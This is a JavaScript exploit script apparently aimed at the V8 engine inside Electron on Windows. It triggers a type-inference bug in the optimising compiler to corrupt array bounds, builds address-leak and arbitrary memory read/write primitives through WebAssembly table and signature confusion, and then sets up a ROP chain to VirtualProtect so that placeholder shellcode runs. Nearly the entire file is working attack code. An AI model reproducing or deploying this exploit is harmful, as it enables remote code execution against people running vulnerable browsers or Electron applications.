
const div = document.getElementById('log1');

const esc = s => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');

const orig = console.log;
console.log = function (...args) {
    orig.apply(console, args);
    div.innerHTML += esc(args.join(' ')) + '<br>';
};

let arr_buf = new ArrayBuffer(8);
let f64_arr = new Float64Array(arr_buf);
let b64_arr = new BigInt64Array(arr_buf);

function ftoi(f) {
  f64_arr[0] = f;
  return b64_arr[0];
}

function itof(i) {
  b64_arr[0] = i;
  return f64_arr[0];
}

function smi(val) {
  return val << 1n;
}

function ToHex(big_int) {
  return "0x" + big_int.toString(16);
}


function hax(trigger) {
  let x;
  delete x?.[y]?.a;
  let hole = y;
  let y;

  let o = {};
  o.maybe_hole = trigger ? hole : "not the hole";  //both:  (Hole | HeapConstant)
  let len = o.maybe_hole.length;                   //infer: (0, 535870888), actual: (-524289, 535870888)
  let sign = Math.sign(len);                       //infer: (0, 1),         actual: (-1, 1)
  let i1 = 2 - (sign + 1);                         //infer: (0, 1),         actual: (0,  2)
  let i2 = 5 - (i1 + 4) >> 1;                      //infer: (0, 0),         actual: (-1, 0)
  let i3 = 2 * i2 + 2;                             //infer: (2, 2),         actual: (0,  2)
  let i4 = i3 >> 1;                                //infer: (1, 1),         actual: (0,  1)
  let i5 = i4 * 100;                               //infer: (100, 100),     actual: (0,  100)

  let arr = new Array(8);                          //array 8 elements       
  let arr2 = [1.1, 2.2];
  let arr3 = [1.1, 2.2];
  let arr4 = [1.1, 2.2];
  let arr5 = [1.1, 2.2];
  arr[0] = 13.37;                                  //convert to HOLEY_DOUBLE_ELEMENTS             

  arr[i5] = 13.37;

  return arr;
}
for (i = 0; i < 0x10000; i++) {
  hax();
}
let normal = hax(false);
let oob_arr = hax(true);
var fl_arr = new Array(5.5, 6.6, 7.7, 8.8);
var obj_arr = new Array({}, {}, {}, {});

console.log(oob_arr.length);

data = ftoi(oob_arr[11]); // fl_arr element and size
ori_victim_arr_elem = data & 0xffffffffn; // get original fl_arr element pointer 

function addrOf(o) {
  oob_arr[11] = itof((0x8n << 32n) | ori_victim_arr_elem); // set fl_arr element pointer & size

  oob_arr[33] = itof((0x8n << 32n) | ori_victim_arr_elem); // set obj_arr element pointer & size
  obj_arr[0] = o;

  return ftoi(fl_arr[0]) & 0xffffffffn;
}

function heap_read64(addr) {

  oob_arr[11] = itof((0x8n << 32n) | (addr - 0x8n)); // set fl_arr element pointer & size. Have to -8 so fl_arr[0] can points to addr
  res = ftoi(fl_arr[0]);
  return res;

}
function heap_write64(addr, val) {

  oob_arr[11] = itof((0x8n << 32n) | (addr - 0x8n)); // set fl_arr element pointer & size. Have to -8 so fl_arr[0] can points to addr
  fl_arr[0] = itof(val);
}


const ARR_SIZE = 0x10000;
const fakeAB = new ArrayBuffer(Number(ARR_SIZE));
const fakeView = new DataView(fakeAB);



const ab_addr = addrOf(fakeAB);
console.log('[+] ab_addr: ' + ToHex(ab_addr));
const raw_handle = heap_read64(ab_addr + 0x28n) & 0xffffffffn;
console.log('[+] raw_handle: ' + ToHex(raw_handle));


const kHeapObjectTag = 1n;
const kWeakHeapObjectTag = 3n;

const kWasmTableObjectMaximumLengthOffset = 0x14n;
const kWasmTableObjectTrustedDispatchTableOffset = 0x1cn;



let dummy_tables = Array(0x100).fill().map(() => new WebAssembly.Table({ initial: 1, maximum: 1, element: 'anyfunc' }));
let dummy_table0 = new WebAssembly.Table({ initial: 1, maximum: 1, element: 'anyfunc' });

// instantiate wasm module
let builder = new WasmModuleBuilder();
let $s = builder.addStruct([makeField(kWasmI64, true)]);
let $sig_ls_ll = builder.addType(makeSig([kWasmI64, kWasmI64], [kWasmI64, wasmRefNullType($s)]));
let $fn = builder.addImport('import', 'fn', $sig_ls_ll);
builder.addDeclarativeElementSegment([$fn]);
let $call_fn = builder.addFunction('call_fn', $sig_ls_ll).addBody([
  kExprLocalGet, 0,
  kExprLocalGet, 1,
  kExprRefFunc, $fn,
  kExprCallRef, $sig_ls_ll,
]).exportFunc();
let instance = builder.instantiate({ import: { fn: () => [42n, null] } });
let { call_fn } = instance.exports;
call_fn(0n, 0n);


let dummy_table1 = new WebAssembly.Table({ initial: 1, maximum: 1, element: 'anyfunc' });
let dummy_table2 = new WebAssembly.Table({ initial: 1, maximum: 1, element: 'anyfunc' });

let h0 = heap_read64(addrOf(dummy_table0) + kWasmTableObjectTrustedDispatchTableOffset);
let h1 = heap_read64(addrOf(dummy_table1) + kWasmTableObjectTrustedDispatchTableOffset);
let h2 = heap_read64(addrOf(dummy_table2) + kWasmTableObjectTrustedDispatchTableOffset);

let h_stride = h2 - h1;
let h_new = (h1 - h0) / h_stride - 1n;
console.log(`[*] ExposedTrustedObject handle: stride = 0x${h_stride.toString(16)}, newly created by wasm = 0x${h_new.toString(16)}`);


let tt = new WebAssembly.Table({ initial: 0, maximum: 0x10, element: 'anyfunc' });

let target_ofs = 0x7n;
console.log(`[*] using target_ofs = 0x${target_ofs.toString(16)}`);
let h_target = h1 - h_stride * target_ofs;
let tt_addr = addrOf(tt);
heap_write64(tt_addr + kWasmTableObjectTrustedDispatchTableOffset, h_target);
tt.grow(0x10);


let builder2 = new WasmModuleBuilder();

let $s2 = builder2.addStruct([makeField(kWasmI64, true)]);
let $sig_ls_ll2 = builder2.addType(makeSig([kWasmI64, kWasmI64], [kWasmI64, wasmRefNullType($s2)]));
let $sig_l_l = builder2.addType(makeSig([kWasmI64], [kWasmI64]));
let $sig_v_ll = builder2.addType(makeSig([kWasmI64, kWasmI64], []));
let $mem = builder2.addMemory64(1);


let $fn2 = builder2.addImport('import', 'fn2', $sig_ls_ll2);


let $called_fn = builder2.addFunction('called_fn', $sig_ls_ll2).addBody([
  kExprLocalGet, 0,
  ...wasmI64Const(-1n),
  kExprI64Eq,
  kExprIf, kWasmI64,
  kExprLocalGet, 1,
  kExprI64LoadMem, 1, 0,
  kExprElse,
  kExprLocalGet, 0,
  kExprLocalGet, 1,
  kExprI64StoreMem, 1, 0,
  ...wasmI64Const(0),
  kExprEnd,
  kExprRefNull, kNullRefCode,
]).exportFunc();

let $read64 = builder2.addFunction('read64', $sig_l_l).addBody([
  kExprLocalGet, 0,
  ...wasmI64Const(0n),
  kExprCallFunction, $fn2,
  kGCPrefix, kExprStructGet, $s2, 0,
  kExprReturn,
]).exportFunc();

let $write64 = builder2.addFunction('write64', $sig_v_ll).addBody([
  kExprLocalGet, 0,
  ...wasmI64Const(0n),
  kExprCallFunction, $fn2,
  kExprLocalGet, 1,
  kGCPrefix, kExprStructSet, $s2, 0,
  kExprReturn,
]).exportFunc();


let instance2 = builder2.instantiate({ import: { fn2: (x) => [0n, x - 7n] } });
let { called_fn, read64, write64 } = instance2.exports;


let trigger_builder = new WasmModuleBuilder();
trigger_builder.addFunction('trigger', kSig_v_v)
  .addBody([])
  .exportFunc();
let trigger_inst = trigger_builder.instantiate();
let trigger_fn = trigger_inst.exports.trigger;



for (let i = 0; i < 0x100000; i++) {
  called_fn(1n, 2n);
}

function sig_read(ofs) {
  // call_fn -> imported call fn == invalid call to called_fn
  return call_fn(-1n, ofs)[0];
}
function sig_write(ofs, val) {
  call_fn(ofs, val)[0];
}


// reps_ pointer at offset 0x10 points to inline reps = sig_addr + 0x28
let reps_ptr = sig_read(0x10n);
let sig_base = reps_ptr - 0x28n;
console.log("[*] sig_base: 0x" + sig_base.toString(16));

// verify: read at offset 0 should be return_count=2
let rc = sig_read(0x00n);
console.log("[*] return_count (expect 2): 0x" + rc.toString(16));





// arbitrary native read
function native_read64(addr) {
  let v = sig_read(addr - sig_base);
  return v < 0n ? v + (1n << 64n) : v;
}

// arbitrary native write  
function native_write64(addr, val) {
  sig_write(addr - sig_base, val);
}

// verify write works on known address
native_write64(sig_base + 0x50n, 0xdededededen);
let rb = native_read64(sig_base + 0x50n);
console.log("[*] write verify (expect 0xdededededen): 0x" + rb.toString(16));


const cage_base = sig_base & 0xffffffff00000000n;
console.log("cage_base: " + ToHex(cage_base));


//offset found in windbg 0x349048

let iso_addr = 0n;
for (let addr = sig_base + 0x348000n; addr < sig_base + 0x34a000n; addr += 8n) {
  let v;
  try { v = native_read64(addr); } catch (e) { continue; }
    if ((v >> 32n) === (cage_base >> 32n) && (v & 0xfffn) === 0x080n) {
        iso_addr = v - 0x80n;
    console.log('[+] iso_addr: ' + ToHex(iso_addr));
    break;
  }
}

let v2 = native_read64(iso_addr);
console.log(ToHex(v2));

if (v2 !== iso_addr) {
    console.log('[-] iso_addr verification failed');
    throw new Error('iso_addr verification failed');
} else {
  console.log('[+] iso_addr verification correct: ' + ToHex(iso_addr));
}

let heap_base = native_read64(iso_addr - 0x08n);

const backing_store = heap_base + (raw_handle << 8n);
console.log('[+] heap_base: ' + ToHex(heap_base));
console.log('[+] backing_store: ' + ToHex(backing_store));


const app_base = native_read64(iso_addr + 0x80n) - 0x43B0800n; //electron!Builtins_DummyBuiltin
const vp_iat = app_base + 0xBA78910n;  //kernel32 virtual protect s -q electron L?0x100000000 KERNEL32!VirtualProtectStub

// shellcode at offset 0x300, app_base at offset 0x250
const SHELLCODE_OFFSET = 0x300n;
const APP_BASE_OFFSET = 0x250n;

fakeView.setBigUint64(Number(APP_BASE_OFFSET), app_base, true);

const shellcode_addr = backing_store + SHELLCODE_OFFSET;
const scratch_addr = backing_store + 0x200n;

//s -b electron L?0x1000000 59 c3

const pop_rcx_ret = app_base + 0xB51B2n;  // 59 c3       pop rcx; ret
const pop_rdx_ret = app_base + 0xB877En;  // 5a c3       pop rdx; ret
const pop_r8_ret  = app_base + 0x3B81C1n; // 41 58 c3    pop r8; ret
const jmp_mem_rax = app_base + 0xCB0F2n;  // ff 20       jmp qword ptr [rax]
const jmp_rbx     = app_base + 0xDC6B2n;  // ff e3       jmp rbx

console.log('[+] app_base: ' + ToHex(app_base));
console.log('[+] vp_iat: ' + ToHex(vp_iat));
console.log('[+] shellcode_addr: ' + ToHex(shellcode_addr));

fakeView.setBigUint64(0x00, pop_rcx_ret, true);


const shellcode = ['0xcc', '0x90', '0x90', '0x90', '0x90', '0x90'];


for (let i = 0; i < shellcode.length; i++) {
    fakeView.setUint8(Number(SHELLCODE_OFFSET) + i, shellcode[i]);
}



let vp_builder = new WasmModuleBuilder();
vp_builder.addFunction('vp_trigger', makeSig([
    kWasmI64, kWasmI64, kWasmI64, kWasmI64, kWasmI64,
    kWasmI64, kWasmI64, kWasmI64, kWasmI64,
    kWasmI64, kWasmI64, kWasmI64, kWasmI64,
    kWasmI64,
], []))
    .addBody([]).exportFunc();
let vp_trigger = vp_builder.instantiate().exports.vp_trigger;



native_write64(iso_addr - 0x08n + 0x2a98n, backing_store - 0x60n);

function asd() {
    vp_trigger(
        vp_iat,          // arg1 → rax
        0x41414141n,              // arg2
        0x42424242n,              // arg3
        shellcode_addr,  // arg4 → rbx
        scratch_addr,    // arg5 → r9 (lpflOldProtect, preserved through chain)
        pop_rcx_ret,     // arg6 → pop_rcx_ret again (2nd run; pops arg7 into rcx)
        shellcode_addr,  // arg7 → rcx
        pop_rdx_ret,     // arg8
        0x1000n,         // arg9 → rdx
        pop_r8_ret,      // arg10
        0x40n,           // arg11 → r8
        jmp_mem_rax,     // arg12 → VirtualProtect (r9 already set)
        jmp_rbx,         // arg13 → shellcode
        0x43434343n,
        0x44444444n,
        0x45454545n
    );
};

/*
*/
